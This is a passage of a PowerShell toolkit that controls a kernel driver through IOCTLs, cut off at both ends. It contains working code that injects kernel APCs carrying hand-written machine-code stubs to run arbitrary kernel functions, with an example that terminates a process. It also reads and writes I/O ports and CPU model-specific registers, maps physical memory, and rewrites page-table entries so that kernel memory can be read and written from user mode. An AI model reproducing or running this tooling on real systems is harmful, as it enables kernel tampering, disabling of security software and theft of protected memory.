            $fb = Read-KernelSafe -Handle $Handle -VA ($pt + $CrossThreadFlags) -Size 4
            if ($fb) {
                $fl = [BitConverter]::ToInt32($fb, 0)
                $p = @()
                if ($fl -band 0x0001) { $p += "Terminated" }
                if ($fl -band 0x0002) { $p += "ThreadInserted" }
                if ($fl -band 0x0004) { $p += "HideFromDebugger" }
                if ($fl -band 0x0008) { $p += "ActiveImpersonation" }
                if ($fl -band 0x0010) { $p += "HardErrDisabled" }
                if ($fl -band 0x0020) { $p += "BreakOnTermination" }
                if ($fl -band 0x01C0) { $p += "SkipMsg" }
                if ($fl -band 0x0E00) { $p += "IoPri:$(($fl -shr 9) -band 7)" }
                if ($fl -band 0x7000) { $p += "PagePri:$(($fl -shr 12) -band 7)" }
                $flagStr = if ($p.Count) { $p -join ',' } else { "None" }
            }
        }

        $threads.Add([PSCustomObject]@{
            '#'        = $guard
            TID        = $tid
            Main       = $false
            State      = $stStr
            WaitReason = $wrStr
            Pri        = $priStr
            BPri       = $bpStr
            PrevMode   = $pmStr
            TEB        = $tebStr
            Flags      = $flagStr
            PETHREAD   = "0x{0:X}" -f $pt
            CreateTime = $ctS
        })

        $flink = Read-KernelInt64Safe -Handle $Handle -VA $flink
    }

    if ($mainIdx -ge 0 -and $mainIdx -lt $threads.Count) {
        $threads[$mainIdx].Main = $true
    }

    #Write-Host "[+] $($threads.Count) threads`n" -ForegroundColor Green
    if ($Format) {
        $threads | Format-Table `
            @{Label='#'; Expression={$_.'#'}; Width=4},
            @{Label='TID'; Expression={$_.TID}; Width=8},
            @{Label='Main'; Expression={$_.Main}; Width=5},
            @{Label='State'; Expression={$_.State}; Width=14},
            @{Label='WaitReason'; Expression={$_.WaitReason}; Width=15},
            @{Label='Pri'; Expression={$_.Pri}; Width=3},
            @{Label='BPri'; Expression={$_.BPri}; Width=4},
            @{Label='PrevMode'; Expression={$_.PrevMode}; Width=8},
            @{Label='TEB'; Expression={$_.TEB}; Width=18},
            @{Label='PETHREAD'; Expression={$_.PETHREAD}; Width=18},
            @{Label='CreateTime'; Expression={$_.CreateTime}; Width=24},
            @{Label='Flags'; Expression={$_.Flags}; Width=50} -Wrap
        return
    }
    $threads
}

# Execute arbitrary kernel function via APC injection into target process thread
<#
Clear-Host; 
Write-Host

$hFile  = Get-DriverHandle -FileName KernelHelper
$ProcID = Start-Process Notepad -PassThru | select -ExpandProperty Id;
Start-Sleep -Milliseconds 500

try {
  $ntBase = [Int64](Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe' | select -ExpandProperty ImageBase)
  $FuncVA = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'PsTerminateProcess')
  $eProc  = Get-ProcessEprocess -Handle $hFile -ProcessId $ProcID | select -ExpandProperty EprocessAddress
  $Params = $([Int64]$eProc, 0L)
Inject-ThreadApc -Handle $hFile -ProcessId $ProcID -FunctionVA $FuncVA -Args $Params
} finally {
  Release-IntPtr -handle $hFile -Method NtHandle
}
#>
function Inject-ThreadApc {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$FunctionVA,
        [Int64[]]$Args = @(),
        [switch]$UserMode
    )

    $ntBase   = [Int64](Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe').ImageBase
    $initVA   = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'KeInitializeApc')
    $insertVA = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'KeInsertQueueApc')
    $mmaipVA  = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'MmAllocateIndependentPages')
    $mmspVA   = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'MmSetPageProtection')
    $mmfipVA  = $ntBase + [Int64](Resolve-SymbolRva -FunctionName 'MmFreeIndependentPages')

    # Resolve thread from PID
    $threads = Get-ThreadInfo -Handle $Handle -ProcessID $ProcessId
    $ThreadAddress = [Convert]::ToInt64(($threads[0].PETHREAD -replace '^0x',''), 16)
    if ($ThreadAddress -eq 0) { Write-Error "No threads found for PID $ProcessId"; return }

    # Code page (RW - write stubs - RX)
    $codePage = (Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmaipVA -Args @(0x1000L, 0xFFFFFFFFL)).ReturnValue
    if ($codePage -eq 0) { Write-Error "MmAllocateIndependentPages (code) failed"; return }
    Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmspVA -Args @($codePage, 0x1000L, 0x04L) | Out-Null

    # Data page (RW - stays writable for return value write-back)
    $dataPage = (Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmaipVA -Args @(0x1000L, 0xFFFFFFFFL)).ReturnValue
    if ($dataPage -eq 0) {
        Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmfipVA -Args @($codePage, 0x1000L) | Out-Null
        Write-Error "MmAllocateIndependentPages (data) failed"; return
    }
    Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmspVA -Args @($dataPage, 0x1000L, 0x04L) | Out-Null

    # KernelRoutine stub (ret)
    Write-KernelVaMemory -Handle $Handle -TargetVA $codePage -Bytes @(0xC3) | Out-Null

    # NormalRoutine stub - reads param struct at rcx, calls [rcx+0] with up to 12 args
    Write-KernelVaMemory -Handle $Handle -TargetVA ($codePage + 0x100) -Bytes @(
        0x55, 0x48,0x8B,0xE9, 0x48,0x83,0xEC,0x60,
        0x48,0x8B,0x4D,0x08, 0x48,0x8B,0x55,0x10, 0x4C,0x8B,0x45,0x18, 0x4C,0x8B,0x4D,0x20,
        0x48,0x8B,0x45,0x28, 0x48,0x89,0x44,0x24,0x20,
        0x48,0x8B,0x45,0x30, 0x48,0x89,0x44,0x24,0x28,
        0x48,0x8B,0x45,0x38, 0x48,0x89,0x44,0x24,0x30,
        0x48,0x8B,0x45,0x40, 0x48,0x89,0x44,0x24,0x38,
        0x48,0x8B,0x45,0x48, 0x48,0x89,0x44,0x24,0x40,
        0x48,0x8B,0x45,0x50, 0x48,0x89,0x44,0x24,0x48,
        0x48,0x8B,0x45,0x58, 0x48,0x89,0x44,0x24,0x50,
        0x48,0x8B,0x45,0x60, 0x48,0x89,0x44,0x24,0x58,
        0xFF,0x55,0x00, 0x48,0x89,0x45,0x68,
        0x48,0x83,0xC4,0x60, 0x5D, 0xC3
    ) | Out-Null

    # Flip code page to RX (HVCI-safe)
    Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmspVA -Args @($codePage, 0x1000L, 0x20L) | Out-Null

    # Param struct on data page: [+0 FunctionVA] [+8..+60 Args1-12] [+68 ReturnValue]
    $buf = [byte[]]::new(0x70)
    [BitConverter]::GetBytes([Int64]$FunctionVA).CopyTo($buf, 0)
    if ($Args -and $Args.Count -gt 0) {
        for ($i = 0; $i -lt [Math]::Min($Args.Count, 12); $i++) {
            [BitConverter]::GetBytes([Int64]$Args[$i]).CopyTo($buf, 8 + $i * 8)
        }
    }
    $structVA = $dataPage
    Write-KernelVaMemory -Handle $Handle -TargetVA $structVA -Bytes $buf | Out-Null

    # KAPC + init + insert
    $kapc = (New-KernelPoolAlloc -Handle $Handle -Size 0x58 -PoolTag 'ApcK').KernelAddress
    Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $initVA -Args @(
        $kapc, $ThreadAddress, 0L, [Int64]$codePage, 0L,
        [Int64]($codePage + 0x100), $(if ($UserMode) {1L} else {0L}), [Int64]$structVA
    ) | Out-Null

    $inserted = (Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $insertVA -Args @($kapc, 0L, 0L, 0L)).ReturnValue -ne 0

    $retVal = 0L
    if ($inserted) {
        Start-Sleep -Milliseconds 200
        $b = (Read-KernelVaToUserAlloc -Handle $Handle -TargetVA ($structVA + 0x68) -Size 8).Bytes
        if ($b) { $retVal = [BitConverter]::ToInt64($b, 0) }
    }

    # Cleanup both pages + KAPC
    Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmfipVA -Args @($codePage, 0x1000L) | Out-Null
    Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $mmfipVA -Args @($dataPage, 0x1000L) | Out-Null
    Free-KernelPoolAlloc -Handle $Handle -KernelAddress $kapc | Out-Null

    [PSCustomObject]@{ Inserted = $inserted; ReturnValue = $retVal; NTSTATUS = '0x{0:X8}' -f [UInt32]($retVal -band 0xFFFFFFFF) }
}
#endregion
#region Port & MSR
# IOCTL_PORT_READ (0x807 -> 0x22201C) | Size: 8 bytes
function Read-IoPort {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int16]$Port,
        [ValidateSet(1, 2, 4)][Byte]$Width = 1
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 8 -TypeSize ([Int16], [Byte], [Byte], [Int32]) -Values ($Port, $Width, 0, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22201C -InOutPtr $inOutPtr -InputSize 8 -OutputSize 8
        $val    = [Int32][Marshal]::ReadInt32($inOutPtr, 4)

        [PSCustomObject]@{
            Port   = $Port
            Width  = $Width
            Value  = $val
            Status = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_PORT_WRITE (0x808 -> 0x222020) | Size: 8 bytes
function Write-IoPort {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int16]$Port,
        [Parameter(Mandatory)][Int32]$Value,
        [ValidateSet(1, 2, 4)][Byte]$Width = 1
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 8 -TypeSize ([Int16], [Byte], [Byte], [Int32]) -Values ($Port, $Width, 0, $Value)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222020 -InOutPtr $inOutPtr -InputSize 8 -OutputSize 0
        [PSCustomObject]@{
            Port   = $Port
            Width  = $Width
            Value  = $Value
            Status = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_MSR_READ (0x80A -> 0x222028) | Size: 16 bytes
function Read-CpuMsr {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$MsrIndex,
        [Int32]$CoreIndex = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int32], [Int32], [Int64]) -Values ($MsrIndex, $CoreIndex, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222028 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 16
        $val    = [Int64][Marshal]::ReadInt64($inOutPtr, 8)

        [PSCustomObject]@{
            MsrIndex  = $MsrIndex
            CoreIndex = $CoreIndex
            Value     = $val
            Status    = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_MSR_WRITE (0x80B -> 0x22202C) | Size: 16 bytes
function Write-CpuMsr {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$MsrIndex,
        [Parameter(Mandatory)][Int64]$Value,
        [Int32]$CoreIndex = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int32], [Int32], [Int64]) -Values ($MsrIndex, $CoreIndex, $Value)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22202C -InOutPtr $inOutPtr -InputSize 16 -OutputSize 0
        [PSCustomObject]@{
            MsrIndex  = $MsrIndex
            CoreIndex = $CoreIndex
            Value     = $Value
            Status    = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Map & Alloc
# IOCTL_MAP_PHYSICAL_MEM (0x803 -> 0x22200C) | Size: 24 bytes
# IOCTL_UNMAP_PHYSICAL_MEM (0x804 -> 0x222010) | Size: 8 bytes
function Map-PhysicalMemoryView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Int64]$Size = 64
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24 -TypeSize ([Int64], [Int64], [Int64]) -Values ($PhysicalAddress, $Size, 0)
    try {
        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22200C -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24
        $mappedPtr = [Marshal]::ReadIntPtr($inOutPtr, 16)

        [PSCustomObject]@{
            PhysicalAddress   = $PhysicalAddress
            Size              = $Size
            MappedUserAddress = $mappedPtr
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Unmap-PhysicalMemoryView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][IntPtr]$MappedUserAddress
    )
    Assert-KernelHandle $Handle

    $unmapPtr = Set-IntPtr -Size 8 -TypeSize ([Int64]) -Values ([Int64]$MappedUserAddress.ToInt64())
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222010 -InOutPtr $unmapPtr -InputSize 8 -OutputSize 0
        [PSCustomObject]@{
            MappedUserAddress = $MappedUserAddress
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $unmapPtr -Method Auto
    }
}

# IOCTL_MAP_IO_SPACE (0x810 -> 0x222040) | Size: 48 bytes
# IOCTL_UNMAP_IO_SPACE (0x811 -> 0x222044) | Size: 16 bytes
function Map-IoSpaceView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Int64]$Size = 4096,
        [ValidateSet('NonCached', 'Cached', 'WriteCombined')][string]$CacheType = 'NonCached',
        [IntPtr]$PreviousUserAddress = [IntPtr]::Zero,
        [Int64]$PreviousSize = 0
    )
    Assert-KernelHandle $Handle

    $cacheId = switch ($CacheType) {
        'NonCached'     { 0 }
        'Cached'        { 1 }
        'WriteCombined' { 2 }
    }

    $inOutPtr = Set-IntPtr -Size 48
    try {
        [Marshal]::WriteInt64($inOutPtr, 0,  $PhysicalAddress)
        [Marshal]::WriteInt64($inOutPtr, 8,  $Size)
        [Marshal]::WriteInt32($inOutPtr, 16, $cacheId)
        [Marshal]::WriteInt32($inOutPtr, 20, 0)
        [Marshal]::WriteInt64($inOutPtr, 24, [Int64]$PreviousUserAddress.ToInt64())
        [Marshal]::WriteInt64($inOutPtr, 32, $PreviousSize)
        [Marshal]::WriteInt64($inOutPtr, 40, 0)

        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222040 -InOutPtr $inOutPtr -InputSize 48 -OutputSize 48
        $mappedPtr = [Marshal]::ReadIntPtr($inOutPtr, 40)

        [PSCustomObject]@{
            PhysicalAddress   = $PhysicalAddress
            Size              = $Size
            CacheType         = $CacheType
            MappedUserAddress = $mappedPtr
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Unmap-IoSpaceView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][IntPtr]$MappedUserAddress,
        [Int64]$Size = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int64], [Int64]) -Values ([Int64]$MappedUserAddress.ToInt64(), $Size)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222044 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 0
        [PSCustomObject]@{
            MappedUserAddress = $MappedUserAddress
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_ALLOC_POOL (0x818 -> 0x222060) | Size: 24 bytes
# IOCTL_FREE_POOL (0x819 -> 0x222064) | Size: 16 bytes
function New-KernelPoolAlloc {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$Size,
        [string]$PoolTag = 'hlpK'
    )
    Assert-KernelHandle $Handle

    # Convert 4-char tag to ULONG (little-endian)
    $tagBytes = [System.Text.Encoding]::ASCII.GetBytes($PoolTag.PadRight(4).Substring(0,4))
    $tagVal   = [BitConverter]::ToInt32($tagBytes, 0)

    $inOutPtr = Set-IntPtr -Size 24
    try {
        [Marshal]::WriteInt64($inOutPtr, 0, [Int64]$Size)         # Size (offset 0)
        [Marshal]::WriteInt32($inOutPtr, 8, [Int32]$tagVal)       # PoolTag (offset 8)
        # Reserved at offset 12 = 0
        # KernelAddress output at offset 16

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222060 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24

        $kernelAddr = [Marshal]::ReadInt64($inOutPtr, 16)

        [PSCustomObject]@{
            Size          = $Size
            PoolTag       = $PoolTag
            KernelAddress = $kernelAddr
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Free-KernelPoolAlloc {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$KernelAddress,
        [string]$PoolTag = 'hlpK'
    )
    Assert-KernelHandle $Handle

    $tagBytes = [System.Text.Encoding]::ASCII.GetBytes($PoolTag.PadRight(4).Substring(0,4))
    $tagVal   = [BitConverter]::ToInt32($tagBytes, 0)

    $inOutPtr = Set-IntPtr -Size 16
    try {
        [Marshal]::WriteInt64($inOutPtr, 0, $KernelAddress)       # KernelAddress (offset 0)
        [Marshal]::WriteInt32($inOutPtr, 8, [Int32]$tagVal)       # PoolTag (offset 8)

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222064 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 0

        [PSCustomObject]@{
            KernelAddress = $KernelAddress
            PoolTag       = $PoolTag
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Bind
function Invoke-UserPteBinding {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$UserVA,
        [Int64]$KernelVA = 0,
        [Int32]$TargetPid = 4,
        [Int64]$UserPtePA = 0,
        [Int64]$OriginalPte = 0,
        [Int64]$WrittenPte = 0,
        [switch]$Restore
    )

    Assert-KernelHandle $Handle

    $ioctrl = if ($Restore) { 0x22206C } else { 0x222068 }
    $structSize = 64

    $inOutPtr = Set-IntPtr -Size $structSize -TypeSize (
        [Int32], [Int32], [Int64], [Int64],
        [Int64], [Int64], [Int64], [Int64],
        [Int32], [Int32]
    ) -Values (
        $ProcessId, $TargetPid, $UserVA, $KernelVA,
        $UserPtePA, $OriginalPte, [Int64]0, $WrittenPte,
        [Int32]0, [Int32]0
    )

    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle `
            -IoCtrlCode $ioctrl -InOutPtr $inOutPtr `
            -InputSize $structSize -OutputSize $structSize

        [PSCustomObject]@{
            ProcessId      = $ProcessId
            UserVA         = $UserVA
            UserPtePA      = [Int64][Marshal]::ReadInt64($inOutPtr, 24)
            OriginalPte    = [Int64][Marshal]::ReadInt64($inOutPtr, 32)
            TargetPA       = [Int64][Marshal]::ReadInt64($inOutPtr, 40)
            WrittenPte     = [Int64][Marshal]::ReadInt64($inOutPtr, 48)
            InternalStatus = [Int32][Marshal]::ReadInt32($inOutPtr, 56)
            Restore        = [bool]$Restore
            Status         = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Map-KernelAddress {
<#
.SYNOPSIS
    Remaps a virtual address into user-mode memory via PTE manipulation.

.DESCRIPTION
    Two code paths controlled by -Kernel:

    -Kernel (driver-side):
        Single IOCTL (Invoke-UserPteBinding) that resolves VA->PA,
        walks the user PTE, performs a CAS swap, and issues an IPI flush
        - all inside the driver.

    Default (user-side):
        Manual multi-step approach:
        1. Resolve target VA -> physical address
        2. Allocate user buffer and walk its page tables
        3. Derive PTE physical address from the PDE
        4. Map PTE into user space via Map-PhysicalMemoryView
        5. Overwrite PTE to point at the target page's PFN
        6. Flush TLB via KeFlushSingleTb

    Both paths return a cleanup object for UnMap-KernelAddress.

.PARAMETER Handle
    Open handle to the KernelHelper driver.

.PARAMETER TargetVA
    Virtual address to map into user space.

.PARAMETER TargetPid
    PID that owns TargetVA.
    4 (default) = System process, 0 = kernel VA, any other = that process.

.PARAMETER RegionSize
    Size of user buffer to allocate (default 0x1000 = one page).

.PARAMETER Kernel
    Use the single-IOCTL driver path instead of manual PTE manipulation.
#>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,

        [Parameter(Mandatory)]
        [Int64]$TargetVA,

        [Int32]$TargetPid = 4,

        [Int64]$RegionSize = 0x1000,

        [switch]$Kernel
    )

    # -- Constants -------------------------------------------------
    $MEM_COMMIT     = [Int32]0x1000
    $MEM_RESERVE    = [Int32]0x2000
    $MEM_RELEASE    = [Int32]0x8000
    $PAGE_READWRITE = [Int32]0x04
    $currentProcess = [IntPtr]::new(-1)
    $currentPID     = [Int32](Get-Process -Id $PID).Id

    # ==============================================================
    #  Step 1 - Allocate user buffer + touch every page
    # ==============================================================

    if ($Kernel) {
        # NtAllocateVirtualMemory path
        [IntPtr]$BaseVA    = [IntPtr]::Zero
        [IntPtr]$allocSize = [IntPtr]::new($RegionSize)

        $allocStatus = $KHNtApi::NtAllocateVirtualMemory(
            $currentProcess, [ref]$BaseVA, [IntPtr]::Zero,
            [ref]$allocSize,
            ($MEM_COMMIT -bor $MEM_RESERVE), $PAGE_READWRITE
        )

        if ($allocStatus -ne 0 -or $BaseVA -eq [IntPtr]::Zero) {
            throw ("[Bind] NtAllocateVirtualMemory failed: 0x{0:X8}" -f $allocStatus)
        }
    }
    else {
        # VirtualAlloc path
        $BaseVA = $KHNtApi::VirtualAlloc(
            [IntPtr]::Zero,
            [IntPtr]::new($RegionSize),
            ($MEM_COMMIT -bor $MEM_RESERVE),
            $PAGE_READWRITE
        )

        if ($BaseVA -eq [IntPtr]::Zero) {
            throw "[Bind] FAILED - VirtualAlloc returned NULL"
        }
    }

    $userVA = [Int64]$BaseVA

    # Touch every page to force PTE materialization
    for ($off = 0; $off -lt [int]$RegionSize; $off += 0x1000) {
        [Marshal]::WriteByte([IntPtr]::new($BaseVA.ToInt64() + $off), 0xAA)
    }

    # ==============================================================
    #  Step 2 - Bind: kernel-side IOCTL  -or-  manual PTE swap
    # ==============================================================

    if ($Kernel) {
        # ----- Single IOCTL: VA->PA + walk PTE + CAS swap + IPI -----
        $bindRes = Invoke-UserPteBinding `
            -Handle $Handle `
            -ProcessId $currentPID `
            -UserVA $userVA `
            -KernelVA $TargetVA `
            -TargetPid $TargetPid

        if (-not $bindRes.Status.Success) {
            # Free on failure
            [IntPtr]$errBase = $BaseVA
            [IntPtr]$errSize = [IntPtr]::Zero
            $null = $KHNtApi::NtFreeVirtualMemory(
                $currentProcess, [ref]$errBase, [ref]$errSize, $MEM_RELEASE)
            throw "[Bind] IOCTL_BIND_USER_PTE failed: NTSTATUS 0x$($bindRes.InternalStatus.ToString('X8'))"
        }

        $byteOffset  = [Int64]($TargetVA -band 0xFFF)
        $readPointer = [IntPtr]::new($BaseVA.ToInt64() + $byteOffset)

        return [PSCustomObject]@{
            BaseVA             = $BaseVA
            ByteOffset         = $byteOffset
            Pointer            = $readPointer
            PtePA              = $bindRes.UserPtePA
            OriginalPTE        = $bindRes.OriginalPte
            WrittenPTE         = $bindRes.WrittenPte
            TargetVA           = $TargetVA
            TargetPA           = $bindRes.TargetPA
            RegionSize         = $RegionSize
            Handle             = $Handle
            BindMethod         = 'Kernel'
            MappedSuccessfully = $true
        }
    }

    # ----- Manual user-side PTE manipulation -----------------------

    $PFN_MASK  = [Int64]0x0000FFFFFFFFF000
    $NX_BIT    = [Int64]0x8000000000000000
    $PTE_FLAGS = [Int64]0x07          # Present | RW | User

    # 2a - Resolve target kernel VA -> physical address
    $targetResult = Convert-VirtualToPhysicalAddress `
        -Handle $Handle -VirtualAddress $TargetVA `
        -ProcessId $TargetPid -LockPage $false

    $targetPA = [Int64]$targetResult.PhysicalAddress
    if ($targetPA -eq 0) {
        $KHNtApi::VirtualFree($BaseVA, [IntPtr]::Zero, $MEM_RELEASE) | Out-Null
        throw "[Bind] FAILED - cannot resolve PA for target VA 0x$($TargetVA.ToString('X16'))"
    }

    $targetPFN = [Int64]($targetPA -band $PFN_MASK)

    # 2b - Walk page tables for user buffer
    $walk = Resolve-PageTableWalk -Handle $Handle `
        -VA $userVA -ProcessID $currentPID

    if ($walk.FailedLevel -and $walk.FailedLevel -ne 0) {
        $KHNtApi::VirtualFree($BaseVA, [IntPtr]::Zero, $MEM_RELEASE) | Out-Null
        throw "[Bind] FAILED - page table walk failed at level $($walk.FailedLevel)"
    }

    $pdeValue = [Int64]$walk.PDE

    # 2c - Derive PTE physical address from PDE
    #   PDE & PFN_MASK  -> physical base of the Page Table page
    #   PT index        -> bits [20:12] of the user VA
    #   PTE PA          -> PT_base + (pt_index * 8)
    $ptPageBase = [Int64]($pdeValue -band $PFN_MASK)
    $ptIndex    = [Int64](($userVA -shr 12) -band 0x1FF)
    $ptePA      = [Int64]($ptPageBase + ($ptIndex * 8))

    # 2d - Map PTE into user space (physical -> user ptr)
    $mapResult  = Map-PhysicalMemoryView -Handle $Handle `
        -PhysicalAddress $ptePA -Size 8
    $ptePointer = $mapResult.MappedUserAddress

    if ($null -eq $ptePointer -or $ptePointer -eq [IntPtr]::Zero -or $ptePointer -eq 0) {
        $KHNtApi::VirtualFree($BaseVA, [IntPtr]::Zero, $MEM_RELEASE) | Out-Null
        throw "[Bind] FAILED - Map-PhysicalMemoryView returned NULL"
    }

    # 2e - Read the original PTE value
    $originalPTE = [Int64][Marshal]::ReadInt64([IntPtr]$ptePointer)

    $walkPTE = [Int64]$walk.PTE
    if ($walkPTE -ne $originalPTE) {
        Write-Warning "[Bind]   PTE walk mismatch! Walked PTE = 0x$($walkPTE.ToString('X16')), mapped PTE = 0x$($originalPTE.ToString('X16'))"
    }

    # 2f - Write new PTE (target PFN + flags)
    $newPTE = [Int64]($targetPFN -bor $PTE_FLAGS -bor $NX_BIT)
    [Marshal]::WriteInt64([IntPtr]$ptePointer, [Int64]$newPTE)

    $verifyPTE = [Int64][Marshal]::ReadInt64([IntPtr]$ptePointer)
    if ($verifyPTE -ne $newPTE) {
        Write-Warning "[Bind] PTE verify mismatch! Wrote 0x$($newPTE.ToString('X16')), read 0x$($verifyPTE.ToString('X16'))"
    }

    # 2g - Unmap PTE view
    Unmap-PhysicalMemoryView -Handle $Handle -MappedUserAddress $ptePointer | Out-Null

    # 2h - Flush TLB for user buffer VA
    try {
        $flushAddr = Resolve-SymbolRva -FunctionName KeFlushSingleTb
        $ntMod     = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
        if ($flushAddr -and $flushAddr -ne 0) {
            Invoke-KernelFunctionAtVa `
                -Handle $Handle `
                -FunctionVA ([Int64]$ntMod.ImageBase + $flushAddr) `
                -Args @($userVA) | Out-Null
        } else {
            Write-Warning "[Bind]   KeFlushSingleTb not found - TLB not explicitly flushed"
        }
    } catch {
        Write-Warning "[Bind]   TLB flush failed: $_"
    }

    # ==============================================================
    #  Done - build result
    # ==============================================================
    $byteOffset  = [Int64]($TargetVA -band 0xFFF)
    $readPointer = [IntPtr]::new($BaseVA.ToInt64() + $byteOffset)

    return [PSCustomObject]@{
        BaseVA             = $BaseVA
        ByteOffset         = $byteOffset
        Pointer            = $readPointer
        PtePA              = $ptePA
        OriginalPTE        = $originalPTE
        WrittenPTE         = $newPTE
        TargetVA           = $TargetVA
        TargetPA           = $targetPA
        RegionSize         = $RegionSize
        Handle             = $Handle
        BindMethod         = 'User'
        MappedSuccessfully = $true
    }
}
function UnMap-KernelAddress {
<#
.SYNOPSIS
    Restores the original PTE and frees the user buffer.

.DESCRIPTION
    Dispatches automatically based on BindResult.BindMethod:
      'Kernel' - single IOCTL restore (Invoke-UserPteBinding -Restore)
      'User'   - manual PTE re-map, write-back, TLB flush

.PARAMETER BindResult
    The object returned by Map-KernelAddress.
#>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [PSCustomObject]$BindResult
    )

    $MEM_RELEASE    = [Int32]0x8000
    $currentProcess = [IntPtr]::new(-1)

    if (-not $BindResult.MappedSuccessfully) { return }

    $Handle = $BindResult.Handle
    $BaseVA = $BindResult.BaseVA
    $userVA = [Int64]$BaseVA

    # ==============================================================
    #  Restore PTE - kernel-side  -or-  manual
    # ==============================================================

    if ($BindResult.BindMethod -eq 'Kernel') {
        # ----- Single IOCTL: CAS restore + IPI flush ---------------
        $currentPID = [Int32]([System.Diagnostics.Process]::GetCurrentProcess().Id)

        $unbindRes = Invoke-UserPteBinding `
            -Handle $Handle `
            -ProcessId $currentPID `
            -UserVA $userVA `
            -UserPtePA $BindResult.PtePA `
            -OriginalPte $BindResult.OriginalPTE `
            -WrittenPte $BindResult.WrittenPTE `
            -Restore

        if (-not $unbindRes.Status.Success) {
            Write-Warning "[Unbind] IOCTL_UNBIND_USER_PTE failed: 0x$($unbindRes.InternalStatus.ToString('X8'))"
        }

        # Free user buffer
        [IntPtr]$freeBase = $BaseVA
        [IntPtr]$freeSize = [IntPtr]::Zero
        $freeStatus = $KHNtApi::NtFreeVirtualMemory(
            $currentProcess, [ref]$freeBase, [ref]$freeSize, $MEM_RELEASE)

        if ($freeStatus -ne 0) {
